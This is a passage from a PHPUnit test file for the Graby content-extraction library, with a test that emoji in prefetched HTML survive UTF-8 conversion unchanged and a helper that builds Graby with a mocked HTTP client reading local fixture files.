        $this->assertStringContainsString($expected, $result->getHtml());
    }

    public function testPrefetchedEmojisAreNotConvertedFromLatin1(): void
    {
        $graby = new Graby(client: new HttpMockClient());
        $input = '<p>🔒️ Apple 💡</p>';
        $graby->setContentAsPrefetched($input);

        $reflection = new \ReflectionClass($graby::class);
        $method = $reflection->getMethod('convert2Utf8');
        $result = $method->invoke($graby, new Response(200, ['Content-Type' => 'text/html'], $input));

        $this->assertSame($input, $result);
    }

    /**
     * Return an instance of graby with a mocked Guzzle client returning data from a predefined file.
     */
    private function getGrabyWithMock(string $filePath, int $status = 200, GrabyConfig $grabyConfig = new GrabyConfig()): Graby
    {
        $response = new Response(
            $status,
            ['content-type' => 'text/html'],
            (string) file_get_contents(__DIR__ . $filePath)
        );

        $client = new HttpMockClient();
        $client->addResponse($response);

        return new Graby($grabyConfig, $client);
    }
}
